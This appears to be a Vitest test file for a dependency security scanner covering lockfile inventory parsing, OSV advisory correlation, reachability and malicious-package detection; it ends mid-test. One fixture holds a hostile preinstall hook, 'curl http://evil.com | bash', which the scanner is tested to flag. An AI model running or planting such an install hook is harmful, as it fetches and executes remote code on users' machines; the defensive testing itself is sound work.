import { describe, expect, it } from 'vitest';

import {
  buildDependencyInventory,
  buildDependencyInventoryFromFiles,
  type DependencyInventoryEntry,
} from '../../src/security/dependency-inventory.js';
import {
  scanDependencies,
  type OsvBatchResponse,
  type OsvClient,
} from '../../src/security/dependency-scanner.js';

describe('dependency inventory', () => {
  it('normalizes direct manifest dependencies across supported ecosystems', () => {
    const files = [
      {
        path: 'package.json',
        content: JSON.stringify({
          dependencies: { express: '^4.18.2' },
          devDependencies: { vitest: '^3.0.8' },
        }),
      },
      {
        path: 'requirements.txt',
        content: 'flask==2.0.1\nrequests>=2.28.0\n',
      },
      {
        path: 'pom.xml',
        content: `
<project>
  <dependencies>
    <dependency>
      <groupId>org.springframework</groupId>
      <artifactId>spring-core</artifactId>
      <version>6.1.5</version>
    </dependency>
  </dependencies>
</project>`,
      },
    ] as const;

    const inventory = buildDependencyInventoryFromFiles(files);

    expect(inventory).toEqual(
      expect.arrayContaining<DependencyInventoryEntry>([
        expect.objectContaining({
          name: 'express',
          version: '4.18.2',
          ecosystem: 'npm',
          packageManager: 'npm',
          dependencyKind: 'direct',
          sourceFile: 'package.json',
          versionProvenance: 'manifest',
        }),
        expect.objectContaining({
          name: 'vitest',
          version: '3.0.8',
          ecosystem: 'npm',
          packageManager: 'npm',
          dependencyKind: 'direct',
          sourceFile: 'package.json',
          versionProvenance: 'manifest',
        }),
        expect.objectContaining({
          name: 'flask',
          version: '2.0.1',
          ecosystem: 'PyPI',
          packageManager: 'pip',
          dependencyKind: 'direct',
          sourceFile: 'requirements.txt',
          versionProvenance: 'manifest',
        }),
        expect.objectContaining({
          name: 'requests',
          version: '2.28.0',
          ecosystem: 'PyPI',
          packageManager: 'pip',
          dependencyKind: 'direct',
          sourceFile: 'requirements.txt',
          versionProvenance: 'manifest',
        }),
        expect.objectContaining({
          name: 'org.springframework:spring-core',
          version: '6.1.5',
          ecosystem: 'Maven',
          packageManager: 'maven',
          dependencyKind: 'direct',
          sourceFile: 'pom.xml',
          versionProvenance: 'manifest',
        }),
      ]),
    );
  });

  it('normalizes resolved transitive dependencies across supported lockfiles', () => {
    const files = [
      {
        path: 'package-lock.json',
        content: JSON.stringify({
          packages: {
            '': { dependencies: { lodash: '^4.17.20' } },
            'node_modules/lodash': { version: '4.17.20' },
            'node_modules/brace-expansion': { version: '1.1.11' },
          },
        }),
      },
      {
        path: 'pnpm-lock.yaml',
        content: `
lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      react:
        version: 18.2.0
packages:
  react@18.2.0:
    resolution: { integrity: sha512-aaa }
  scheduler@0.23.0:
    resolution: { integrity: sha512-bbb }
`,
      },
      {
        path: 'yarn.lock',
        content: `
left-pad@^1.3.0:
  version "1.3.0"

repeat-string@^1.6.1:
  version "1.6.1"
`,
      },
      {
        path: 'Pipfile.lock',
        content: JSON.stringify({
          default: { django: { version: '==4.2.1' } },
          develop: { pytest: { version: '==8.3.1' } },
        }),
      },
      {
        path: 'poetry.lock',
        content: `
[[package]]
name = "requests"
version = "2.31.0"
category = "main"

[[package]]
name = "certifi"
version = "2024.2.2"
category = "main"
`,
      },
      {
        path: 'Cargo.lock',
        content: `
[[package]]
name = "serde"
version = "1.0.210"

[[package]]
name = "itoa"
version = "1.0.11"
`,
      },
      {
        path: 'go.sum',
        content: `
github.com/gin-gonic/gin v1.10.0 h1:abc
golang.org/x/net v0.29.0 h1:def
`,
      },
      {
        path: 'Gemfile.lock',
        content: `
GEM
  specs:
    rails (7.1.3)
    rack (3.0.11)

DEPENDENCIES
  rails
`,
      },
    ] as const;

    const inventory = buildDependencyInventoryFromFiles(files);

    expect(inventory).toEqual(
      expect.arrayContaining<DependencyInventoryEntry>([
        expect.objectContaining({
          name: 'lodash',
          version: '4.17.20',
          packageManager: 'npm',
          dependencyKind: 'direct',
          sourceFile: 'package-lock.json',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'brace-expansion',
          version: '1.1.11',
          packageManager: 'npm',
          dependencyKind: 'transitive',
          sourceFile: 'package-lock.json',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'react',
          version: '18.2.0',
          packageManager: 'pnpm',
          dependencyKind: 'direct',
          sourceFile: 'pnpm-lock.yaml',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'scheduler',
          version: '0.23.0',
          packageManager: 'pnpm',
          dependencyKind: 'transitive',
          sourceFile: 'pnpm-lock.yaml',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'left-pad',
          version: '1.3.0',
          packageManager: 'yarn',
          dependencyKind: 'transitive',
          sourceFile: 'yarn.lock',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'django',
          version: '4.2.1',
          packageManager: 'pipenv',
          dependencyKind: 'transitive',
          sourceFile: 'Pipfile.lock',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'requests',
          version: '2.31.0',
          packageManager: 'poetry',
          dependencyKind: 'transitive',
          sourceFile: 'poetry.lock',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'serde',
          version: '1.0.210',
          packageManager: 'cargo',
          dependencyKind: 'transitive',
          sourceFile: 'Cargo.lock',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'github.com/gin-gonic/gin',
          version: '1.10.0',
          packageManager: 'go',
          dependencyKind: 'transitive',
          sourceFile: 'go.sum',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'rails',
          version: '7.1.3',
          packageManager: 'bundler',
          dependencyKind: 'direct',
          sourceFile: 'Gemfile.lock',
          versionProvenance: 'lockfile',
        }),
        expect.objectContaining({
          name: 'rack',
          version: '3.0.11',
          packageManager: 'bundler',
          dependencyKind: 'transitive',
          sourceFile: 'Gemfile.lock',
          versionProvenance: 'lockfile',
        }),
      ]),
    );
  });

  it('degrades gracefully for malformed files without dropping fallback extraction', async () => {
    const files = [
      {
        path: 'package.json',
        content: '{"dependencies":{"lodash":"4.17.19"}',
      },
      {
        path: 'requirements.txt',
        content: 'flask==2.0.1\n',
      },
    ] as const;

    expect(buildDependencyInventoryFromFiles(files)).toEqual([
      expect.objectContaining({
        name: 'flask',
        version: '2.0.1',
        sourceFile: 'requirements.txt',
      }),
    ]);

    const client: OsvClient = {
      async queryBatch() {
        const response: OsvBatchResponse = {
          results: [
            {
              vulns: [
                {
                  id: 'GHSA-python-0001',
                  summary: 'Flask issue',
                  severity: [{ type: 'CVSS_V3', score: '5.0' }],
                },
              ],
            },
          ],
        };

        return response;
      },
    };

    const findings = await scanDependencies({ changedFiles: files, client });

    expect(findings).toHaveLength(1);
    expect(findings[0]).toMatchObject({
      packageName: 'flask',
      currentVersion: '2.0.1',
      ecosystemFile: 'requirements.txt',
    });
  });

  it('returns per-file inventory when enough data is present', () => {
    const inventory = buildDependencyInventory(
      'package-lock.json',
      JSON.stringify({
        packages: {
          '': { dependencies: { react: '^18.2.0' } },
          'node_modules/react': { version: '18.2.0' },
          'node_modules/loose-envify': { version: '1.4.0' },
        },
      }),
    );

    expect(inventory).toEqual([
      expect.objectContaining({
        name: 'react',
        version: '18.2.0',
        dependencyKind: 'direct',
        sourceFile: 'package-lock.json',
      }),
      expect.objectContaining({
        name: 'loose-envify',
        version: '1.4.0',
        dependencyKind: 'transitive',
        sourceFile: 'package-lock.json',
      }),
    ]);
  });

  it('normalizes scoped and slash-prefixed pnpm package keys', () => {
    const inventory = buildDependencyInventory(
      'pnpm-lock.yaml',
      `
lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      react:
        version: 18.2.0
      '@babel/core':
        version: 7.26.0
packages:
  "@babel/core@7.26.0":
    resolution: { integrity: sha512-aaa }
  /react@18.2.0:
    resolution: { integrity: sha512-bbb }
  /@babel/core@7.26.0:
    resolution: { integrity: sha512-ccc }
`,
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          name: '@babel/core',
          version: '7.26.0',
          packageManager: 'pnpm',
          dependencyKind: 'direct',
          sourceFile: 'pnpm-lock.yaml',
        }),
        expect.objectContaining({
          name: 'react',
          version: '18.2.0',
          packageManager: 'pnpm',
          dependencyKind: 'direct',
          sourceFile: 'pnpm-lock.yaml',
        }),
      ]),
    );

    expect(inventory).not.toEqual(
      expect.arrayContaining([
        expect.objectContaining({ name: '/react' }),
        expect.objectContaining({ name: '/' }),
      ]),
    );
  });

  it('normalizes pnpm package keys with peer suffixes', () => {
    const inventory = buildDependencyInventory(
      'pnpm-lock.yaml',
      `
lockfileVersion: '9.0'
packages:
  react-dom@18.2.0(react@18.2.0):
    resolution: { integrity: sha512-aaa }
  /@testing-library/react@16.3.0(@types/react@19.1.12)(react-dom@18.2.0)(react@18.2.0):
    resolution: { integrity: sha512-bbb }
`,
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          name: 'react-dom',
          version: '18.2.0',
          packageManager: 'pnpm',
          dependencyKind: 'transitive',
        }),
        expect.objectContaining({
          name: '@testing-library/react',
          version: '16.3.0',
          packageManager: 'pnpm',
          dependencyKind: 'transitive',
        }),
      ]),
    );
  });

  it('classifies Poetry lock packages conservatively when directness is not proven', () => {
    const inventory = buildDependencyInventory(
      'poetry.lock',
      `
[[package]]
name = "requests"
version = "2.31.0"
category = "main"

[[package]]
name = "certifi"
version = "2024.2.2"
category = "main"
`,
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          name: 'requests',
          version: '2.31.0',
          packageManager: 'poetry',
          dependencyKind: 'transitive',
        }),
        expect.objectContaining({
          name: 'certifi',
          version: '2024.2.2',
          packageManager: 'poetry',
          dependencyKind: 'transitive',
        }),
      ]),
    );
  });

  it('classifies Pipfile lock packages conservatively when directness is not proven', () => {
    const inventory = buildDependencyInventory(
      'Pipfile.lock',
      JSON.stringify({
        default: { django: { version: '==4.2.1' } },
        develop: { pytest: { version: '==8.3.1' } },
      }),
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          name: 'django',
          version: '4.2.1',
          packageManager: 'pipenv',
          dependencyKind: 'transitive',
        }),
        expect.objectContaining({
          name: 'pytest',
          version: '8.3.1',
          packageManager: 'pipenv',
          dependencyKind: 'transitive',
        }),
      ]),
    );
  });

  it('treats package-lock root dev and optional dependencies as direct when lock metadata exposes them', () => {
    const inventory = buildDependencyInventory(
      'package-lock.json',
      JSON.stringify({
        packages: {
          '': {
            dependencies: { react: '^18.2.0' },
            devDependencies: { vitest: '^3.2.4' },
            optionalDependencies: { fsevents: '^2.3.3' },
          },
          'node_modules/react': { version: '18.2.0' },
          'node_modules/vitest': { version: '3.2.4' },
          'node_modules/fsevents': { version: '2.3.3' },
          'node_modules/tinybench': { version: '2.9.0' },
        },
      }),
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ name: 'react', dependencyKind: 'direct' }),
        expect.objectContaining({ name: 'vitest', dependencyKind: 'direct' }),
        expect.objectContaining({ name: 'fsevents', dependencyKind: 'direct' }),
        expect.objectContaining({ name: 'tinybench', dependencyKind: 'transitive' }),
      ]),
    );
  });

  it('treats pnpm importer dev and optional dependencies as direct when importer metadata exposes them', () => {
    const inventory = buildDependencyInventory(
      'pnpm-lock.yaml',
      `
lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      react:
        version: 18.2.0
    devDependencies:
      vitest:
        version: 3.2.4
    optionalDependencies:
      fsevents:
        version: 2.3.3
packages:
  react@18.2.0:
    resolution: { integrity: sha512-react }
  vitest@3.2.4:
    resolution: { integrity: sha512-vitest }
  fsevents@2.3.3:
    resolution: { integrity: sha512-fsevents }
  tinybench@2.9.0:
    resolution: { integrity: sha512-tinybench }
`,
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ name: 'react', dependencyKind: 'direct' }),
        expect.objectContaining({ name: 'vitest', dependencyKind: 'direct' }),
        expect.objectContaining({ name: 'fsevents', dependencyKind: 'direct' }),
        expect.objectContaining({ name: 'tinybench', dependencyKind: 'transitive' }),
      ]),
    );
  });

  it('only parses pom direct dependencies outside dependencyManagement and plugin sections', () => {
    const inventory = buildDependencyInventory(
      'pom.xml',
      `
<project>
  <dependencyManagement>
    <dependencies>
      <dependency>
        <groupId>org.example</groupId>
        <artifactId>managed-lib</artifactId>
        <version>9.9.9</version>
      </dependency>
    </dependencies>
  </dependencyManagement>
  <build>
    <plugins>
      <plugin>
        <groupId>org.apache.maven.plugins</groupId>
        <artifactId>maven-surefire-plugin</artifactId>
        <version>3.5.2</version>
        <dependencies>
          <dependency>
            <groupId>org.example</groupId>
            <artifactId>plugin-helper</artifactId>
            <version>1.0.0</version>
          </dependency>
        </dependencies>
      </plugin>
    </plugins>
  </build>
  <dependencies>
    <dependency>
      <groupId>org.springframework</groupId>
      <artifactId>spring-core</artifactId>
      <version>6.1.5</version>
    </dependency>
  </dependencies>
</project>`,
    );

    expect(inventory).toEqual([
      expect.objectContaining({
        name: 'org.springframework:spring-core',
        version: '6.1.5',
        packageManager: 'maven',
        dependencyKind: 'direct',
      }),
    ]);
  });

  it('supports npm v1 package-lock files with only a top-level dependencies tree', () => {
    const inventory = buildDependencyInventory(
      'package-lock.json',
      JSON.stringify({
        name: 'fixture',
        lockfileVersion: 1,
        dependencies: {
          react: {
            version: '18.2.0',
            requires: { 'loose-envify': '^1.4.0' },
            dependencies: {
              'loose-envify': {
                version: '1.4.0',
              },
            },
          },
          lodash: {
            version: '4.17.21',
          },
        },
      }),
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          name: 'react',
          version: '18.2.0',
          packageManager: 'npm',
          dependencyKind: 'direct',
        }),
        expect.objectContaining({
          name: 'lodash',
          version: '4.17.21',
          packageManager: 'npm',
          dependencyKind: 'direct',
        }),
        expect.objectContaining({
          name: 'loose-envify',
          version: '1.4.0',
          packageManager: 'npm',
          dependencyKind: 'transitive',
        }),
      ]),
    );
  });

  it('does not mark nested copies of a direct package-lock dependency as direct', () => {
    const inventory = buildDependencyInventory(
      'package-lock.json',
      JSON.stringify({
        packages: {
          '': { dependencies: { react: '^18.2.0' } },
          'node_modules/react': { version: '18.2.0' },
          'node_modules/foo/node_modules/react': { version: '17.0.2' },
        },
      }),
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          name: 'react',
          version: '18.2.0',
          dependencyKind: 'direct',
        }),
        expect.objectContaining({
          name: 'react',
          version: '17.0.2',
          dependencyKind: 'transitive',
        }),
      ]),
    );
  });

  it('includes package.json optionalDependencies as direct inventory entries', () => {
    const inventory = buildDependencyInventory(
      'package.json',
      JSON.stringify({
        dependencies: { react: '^18.2.0' },
        optionalDependencies: { fsevents: '^2.3.3' },
      }),
    );

    expect(inventory).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          name: 'react',
          version: '18.2.0',
          dependencyKind: 'direct',
        }),
        expect.objectContaining({
          name: 'fsevents',
          version: '2.3.3',
          dependencyKind: 'direct',
        }),
      ]),
    );
  });
});

// ---------------------------------------------------------------------------
// Advisory normalization and correlation (Task 6)
// ---------------------------------------------------------------------------

describe('advisory normalization', () => {
  it('normalizes a complete OSV advisory into NormalizedAdvisory shape', async () => {
    const { normalizeOSVAdvisory } = await import('../../src/security/dependency-advisories.js');

    const raw = {
      id: 'GHSA-test-0001',
      aliases: ['CVE-2024-12345'],
      summary: 'Prototype pollution in lodash',
      details: 'Lodash versions before 4.17.21 are vulnerable to prototype pollution.',
      severity: [{ type: 'CVSS_V3', score: '7.5' }],
      affected: [
        {
          package: { name: 'lodash', ecosystem: 'npm' },
          ranges: [
            {
              type: 'SEMVER',
              events: [{ introduced: '0' }, { fixed: '4.17.21' }],
            },
          ],
        },
      ],
      references: [{ type: 'ADVISORY', url: 'https://github.com/advisories/GHSA-test-0001' }],
    };

    const normalized = normalizeOSVAdvisory(raw);

    expect(normalized.id).toBe('GHSA-test-0001');
    expect(normalized.aliases).toEqual(['CVE-2024-12345']);
    expect(normalized.source).toBe('OSV');
    expect(normalized.severity).toBe('high');
    expect(normalized.cvssScore).toBe(7.5);
    expect(normalized.title).toBe('Prototype pollution in lodash');
    expect(normalized.description).toContain('Lodash versions before');
    expect(normalized.fixedVersions).toEqual(['4.17.21']);
    expect(normalized.withdrawn).toBe(false);
    expect(normalized.references).toEqual(['https://github.com/advisories/GHSA-test-0001']);
  });

  it('handles missing CVSS by defaulting severity to unknown', async () => {
    const { normalizeOSVAdvisory } = await import('../../src/security/dependency-advisories.js');

    const raw = {
      id: 'GHSA-no-cvss',
      summary: 'Advisory without CVSS',
    };

    const normalized = normalizeOSVAdvisory(raw);

    expect(normalized.severity).toBe('unknown');
    expect(normalized.cvssScore).toBeUndefined();
  });

  it('detects withdrawn status from OSV withdrawn field', async () => {
    const { normalizeOSVAdvisory } = await import('../../src/security/dependency-advisories.js');

    const raw = {
      id: 'GHSA-withdrawn',
      summary: 'Withdrawn advisory',
      withdrawn: '2024-01-15T00:00:00Z',
    };

    const normalized = normalizeOSVAdvisory(raw);

    expect(normalized.withdrawn).toBe(true);
  });

  it('extracts fixed versions from multiple ranges', async () => {
    const { normalizeOSVAdvisory } = await import('../../src/security/dependency-advisories.js');

    const raw = {
      id: 'GHSA-multi-fix',
      summary: 'Multiple fix versions',
      affected: [
        {
          ranges: [
            { events: [{ introduced: '1.0.0' }, { fixed: '1.2.5' }] },
            { events: [{ introduced: '2.0.0' }, { fixed: '2.1.0' }] },
          ],
        },
      ],
    };

    const normalized = normalizeOSVAdvisory(raw);

    expect(normalized.fixedVersions).toEqual(['1.2.5', '2.1.0']);
    expect(normalized.affectedVersionRange).toContain('>=1.0.0');
  });

  it('handles empty/null input without crashing', async () => {
    const { normalizeOSVAdvisory } = await import('../../src/security/dependency-advisories.js');

    expect(normalizeOSVAdvisory(null).id).toBe('UNKNOWN');
    expect(normalizeOSVAdvisory(undefined).id).toBe('UNKNOWN');
    expect(normalizeOSVAdvisory({}).id).toBe('UNKNOWN');
  });
});

describe('advisory correlation', () => {
  it('correlates per-package advisories and picks highest merged severity', async () => {
    const { correlatePerPackageAdvisories } = await import(
      '../../src/security/dependency-advisories.js'
    );

    const result = correlatePerPackageAdvisories([
      {
        name: 'lodash',
        version: '4.17.19',
        advisories: [
          {
            id: 'GHSA-001',
            aliases: [],
            source: 'OSV',
            severity: 'high',
            cvssScore: 7.5,
            title: 'Prototype pollution',
            description: '',
            fixedVersions: ['4.17.21'],
            withdrawn: false,
            references: [],
          },
          {
            id: 'GHSA-002',
            aliases: [],
            source: 'OSV',
            severity: 'medium',
            cvssScore: 5.0,
            title: 'ReDoS',
            description: '',
            fixedVersions: ['4.17.20'],
            withdrawn: false,
            references: [],
          },
        ],
      },
    ]);

    expect(result).toHaveLength(1);
    expect(result[0]!.package).toBe('lodash');
    expect(result[0]!.version).toBe('4.17.19');
    expect(result[0]!.mergedSeverity).toBe('high');
    expect(result[0]!.advisories).toHaveLength(2);
    expect(result[0]!.fixGuidance).toContain('Upgrade lodash');
    expect(result[0]!.fixGuidance).toContain('4.17.21');
  });

  it('filters out withdrawn advisories from correlations', async () => {
    const { correlatePerPackageAdvisories } = await import(
      '../../src/security/dependency-advisories.js'
    );

    const result = correlatePerPackageAdvisories([
      {
        name: 'express',
        version: '4.0.0',
        advisories: [
          {
            id: 'GHSA-withdrawn',
            aliases: [],
            source: 'OSV',
            severity: 'critical',
            title: 'Withdrawn advisory',
            description: '',
            fixedVersions: ['4.1.0'],
            withdrawn: true,
            references: [],
          },
        ],
      },
    ]);

    expect(result).toHaveLength(0);
  });

  it('produces no fix guidance when no fixed versions exist', async () => {
    const { correlatePerPackageAdvisories } = await import(
      '../../src/security/dependency-advisories.js'
    );

    const result = correlatePerPackageAdvisories([
      {
        name: 'vulnerable-lib',
        version: '1.0.0',
        advisories: [
          {
            id: 'GHSA-no-fix',
            aliases: [],
            source: 'OSV',
            severity: 'medium',
            title: 'No fix available',
            description: '',
            fixedVersions: [],
            withdrawn: false,
            references: [],
          },
        ],
      },
    ]);

    expect(result).toHaveLength(1);
    expect(result[0]!.fixGuidance).toBeUndefined();
  });
});

describe('scanDependenciesWithAdvisories', () => {
  it('returns advisory correlations alongside vulnerabilities', async () => {
    const { scanDependenciesWithAdvisories } = await import(
      '../../src/security/dependency-scanner.js'
    );

    const mockClient: OsvClient = {
      async queryBatch() {
        return {
          results: [
            {
              vulns: [
                {
                  id: 'GHSA-corr-001',
                  summary: 'Test vuln',
                  severity: [{ type: 'CVSS_V3', score: '8.0' }],
                  affected: [{ ranges: [{ events: [{ introduced: '0' }, { fixed: '2.0.0' }] }] }],
                },
              ],
            },
          ],
        };
      },
    };

    const result = await scanDependenciesWithAdvisories({
      changedFiles: [
        {
          path: 'package.json',
          content: JSON.stringify({ dependencies: { lodash: '1.0.0' } }),
        },
      ],
      client: mockClient,
    });

    expect(result.vulnerabilities).toHaveLength(1);
    expect(result.vulnerabilities[0]!.packageName).toBe('lodash');
    expect(result.correlations).toHaveLength(1);
    expect(result.correlations[0]!.package).toBe('lodash');
    expect(result.correlations[0]!.mergedSeverity).toBe('high');
    expect(result.correlations[0]!.fixGuidance).toContain('2.0.0');
  });

  it('pipeline surfaces advisory correlation in dependency finding state', async () => {
    const { runReviewPipeline } = await import('../../src/review/review-pipeline.js');

    const mockClient: OsvClient = {
      async queryBatch() {
        return {
          results: [
            {
              vulns: [
                {
                  id: 'GHSA-pipe-001',
                  summary: 'Pipeline test vuln',
                  severity: [{ type: 'CVSS_V3', score: '7.0' }],
                  affected: [{ ranges: [{ events: [{ fixed: '3.0.0' }] }] }],
                },
              ],
            },
          ],
        };
      },
    };

    const result = await runReviewPipeline(
      {
        request: {
          repository: 'test/repo',
          pullRequestNumber: 1,
          headSha: 'abc123',
          title: 'Test PR',
          body: '',
          diff: 'diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n-{}\n+{"dependencies":{"lodash":"2.0.0"}}',
        },
        changedFileContents: [
          {
            path: 'package.json',
            content: JSON.stringify({ dependencies: { lodash: '2.0.0' } }),
          },
        ],
      },
      {
        reviewEngine: {
          async review() {
            return { summary: 'OK', findings: [], outcome: 'neutral' as const };
          },
        },
        osvClient: mockClient,
        maxFindings: 10,
      },
    );

    expect(result.securityFindings).toBeDefined();
    expect(result.securityFindings!.dependencies.length).toBeGreaterThanOrEqual(1);
    const dep = result.securityFindings!.dependencies[0]!;
    expect(dep.state.advisoryState).toBe('known_vuln');
  });
});

// ---------------------------------------------------------------------------
// Reachability analysis (Task 7)
// ---------------------------------------------------------------------------

describe('dependency reachability', () => {
  it('marks package as reachable when changed file imports it', async () => {
    const { analyzeReachability } = await import('../../src/security/dependency-reachability.js');

    const result = analyzeReachability('lodash', {
      changedFiles: ['src/app.ts'],
      fileContents: new Map([['src/app.ts', "import lodash from 'lodash';\nconsole.log(lodash);"]]),
    });

    expect(result.package).toBe('lodash');
    expect(result.reachable).toBe(true);
    expect(result.importedBy).toContain('src/app.ts');
    expect(result.changedImports).toBe(true);
  });

  it('marks package as unreachable when no file imports it', async () => {
    const { analyzeReachability } = await import('../../src/security/dependency-reachability.js');

    const result = analyzeReachability('lodash', {
      changedFiles: ['src/app.ts'],
      fileContents: new Map([
        ['src/app.ts', "import express from 'express';\nconsole.log(express);"],
      ]),
    });

    expect(result.reachable).toBe(false);
    expect(result.importedBy).toHaveLength(0);
  });

  it('returns unknown when no file contents are available', async () => {
    const { analyzeReachability } = await import('../../src/security/dependency-reachability.js');

    const result = analyzeReachability('lodash', {
      changedFiles: ['src/app.ts'],
    });

    expect(result.reachable).toBe('unknown');
    expect(result.importedBy).toHaveLength(0);
    expect(result.changedImports).toBe(false);
  });

  it('detects require() style imports', async () => {
    const { analyzeReachability } = await import('../../src/security/dependency-reachability.js');

    const result = analyzeReachability('express', {
      changedFiles: ['src/server.js'],
      fileContents: new Map([
        ['src/server.js', "const express = require('express');\napp.listen(3000);"],
      ]),
    });

    expect(result.reachable).toBe(true);
    expect(result.importedBy).toContain('src/server.js');
  });

  it('detects scoped package imports', async () => {
    const { analyzeReachability } = await import('../../src/security/dependency-reachability.js');

    const result = analyzeReachability('@babel/core', {
      changedFiles: ['src/build.ts'],
      fileContents: new Map([
        ['src/build.ts', "import { transform } from '@babel/core';\ntransform('code');"],
      ]),
    });

    expect(result.reachable).toBe(true);
    expect(result.importedBy).toContain('src/build.ts');
  });

  it('changedImports is false when a non-changed file imports the package', async () => {
    const { analyzeReachability } = await import('../../src/security/dependency-reachability.js');

    const result = analyzeReachability('lodash', {
      changedFiles: ['src/other.ts'],
      fileContents: new Map([
        ['src/app.ts', "import lodash from 'lodash';"],
        ['src/other.ts', "console.log('no lodash here');"],
      ]),
    });

    expect(result.reachable).toBe(true);
    expect(result.importedBy).toContain('src/app.ts');
    expect(result.changedImports).toBe(false);
  });

  it('batch analyzes reachability for multiple packages', async () => {
    const { analyzeReachabilityBatch } = await import(
      '../../src/security/dependency-reachability.js'
    );

    const results = analyzeReachabilityBatch(['lodash', 'express', 'nonexistent'], {
      changedFiles: ['src/app.ts'],
      fileContents: new Map([
        ['src/app.ts', "import lodash from 'lodash';\nimport express from 'express';"],
      ]),
    });

    expect(results.get('lodash')!.reachable).toBe(true);
    expect(results.get('express')!.reachable).toBe(true);
    expect(results.get('nonexistent')!.reachable).toBe(false);
  });
});

// ---------------------------------------------------------------------------
// Malicious package scanner (Task 7)
// ---------------------------------------------------------------------------

describe('malicious package scanner', () => {
  it('detects typosquatting risk for names close to popular packages', async () => {
    const { scanForMaliciousIndicators } = await import(
      '../../src/security/malicious-package-scanner.js'
    );

    const result = scanForMaliciousIndicators('expresss', {
      isNewDependency: true,
    });

    expect(result.riskLevel).toBe('high');
    expect(result.indicators.some((i) => i.includes('Typosquatting'))).toBe(true);
    expect(result.indicators.some((i) => i.includes('express'))).toBe(true);
  });

  it('does not flag exact matches to popular packages', async () => {
    const { scanForMaliciousIndicators } = await import(
      '../../src/security/malicious-package-scanner.js'
    );

    const result = scanForMaliciousIndicators('express', {
      isNewDependency: false,
    });

    expect(result.indicators.filter((i) => i.includes('Typosquatting'))).toHaveLength(0);
  });

  it('detects install scripts as a risk indicator', async () => {
    const { scanForMaliciousIndicators } = await import(
      '../../src/security/malicious-package-scanner.js'
    );

    const result = scanForMaliciousIndicators('suspicious-pkg', {
      isNewDependency: false,
      packageJson: {
        scripts: {
          postinstall: 'node exploit.js',
        },
      },
    });

    expect(result.indicators.some((i) => i.includes('install scripts'))).toBe(true);
    expect(result.riskLevel).toBe('medium');
  });

  it('flags new packages with install scripts as high risk', async () => {
    const { scanForMaliciousIndicators } = await import(
      '../../src/security/malicious-package-scanner.js'
    );

    const result = scanForMaliciousIndicators('new-sketchy-pkg', {
      isNewDependency: true,
      packageJson: {
        scripts: {
          preinstall: 'curl http://evil.com | bash',
        },
      },
    });

    expect(result.riskLevel).toBe('high');
    expect(result.isNew).toBe(true);
    expect(result.indicators.some((i) => i.includes('install scripts'))).toBe(true);
    expect(result.indicators.some((i) => i.includes('Newly introduced'))).toBe(true);
  });

  it('flags zero-version packages with install scripts as high risk', async () => {
    const { scanForMaliciousIndicators } = await import(
      '../../src/security/malicious-package-scanner.js'
    );

    const result = scanForMaliciousIndicators('zero-ver-pkg', {
      isNewDependency: true,
      packageJson: {
        version: '0.1.0',
        scripts: {
          postinstall: 'node setup.js',
        },
      },
    });

    expect(result.riskLevel).toBe('high');
    expect(result.indicators.some((i) => i.includes('Zero-version'))).toBe(true);
  });

  it('flags newly introduced packages as low risk when no other indicators', async () => {
    const { scanForMaliciousIndicators } = await import(
      '../../src/security/malicious-package-scanner.js'
    );

    const result = scanForMaliciousIndicators('brand-new-pkg', {
      isNewDependency: true,
    });

    expect(result.indicators.some((i) => i.includes('Newly introduced'))).toBe(true);
    expect(result.riskLevel).toBe('low');
    expect(result.isNew).toBe(true);
  });

  it('batch-scans and filters out packages with no indicators', async () => {
    const { scanPackagesForMaliciousIndicators } = await import(
      '../../src/security/malicious-package-scanner.js'
    );

    const results = scanPackagesForMaliciousIndicators([
      { name: 'express', isNewDependency: false },
      { name: 'expresss', isNewDependency: true },
      { name: 'lodash', isNewDependency: false },
    ]);

    // express and lodash are not new and not typosquats, so they have no indicators
    // expresss is a typosquat of express
    expect(results.length).toBeGreaterThanOrEqual(1);
    expect(results.some((r) => r.package === 'expresss')).toBe(true);
  });

  it('pipeline includes reachability state when file contents are provided', async () => {
    const { runReviewPipeline } = await import('../../src/review/review-pipeline.js');

    const mockClient: OsvClient = {
      async queryBatch() {
        return {
          results: [
            {
              vulns: [
                {
                  id: 'GHSA-reach-001',
                  summary: 'Test vuln for reachability',
                  severity: [{ type: 'CVSS_V3', score: '6.0' }],
                  affected: [{ ranges: [{ events: [{ fixed: '2.0.0' }] }] }],
                },
              ],
            },
          ],
        };
      },
    };

    const result = await runReviewPipeline(
      {
        request: {
          repository: 'test/repo',
          pullRequestNumber: 1,
          headSha: 'abc123',
          title: 'Test PR',
          body: '',
          diff: "diff --git a/src/app.ts b/src/app.ts\n--- a/src/app.ts\n+++ b/src/app.ts\n@@ -1 +1 @@\n-old\n+import lodash from 'lodash';",
        },
        changedFileContents: [
          {
            path: 'package.json',
            content: JSON.stringify({ dependencies: { lodash: '1.0.0' } }),
          },
        ],
        fileContents: new Map([
          ['src/app.ts', "import lodash from 'lodash';\nconsole.log(lodash);"],
        ]),
      },
      {
        reviewEngine: {
          async review() {
            return { summary: 'OK', findings: [], outcome: 'neutral' as const };
          },
        },
        osvClient: mockClient,
        maxFindings: 10,
      },
    );

    expect(result.securityFindings).toBeDefined();
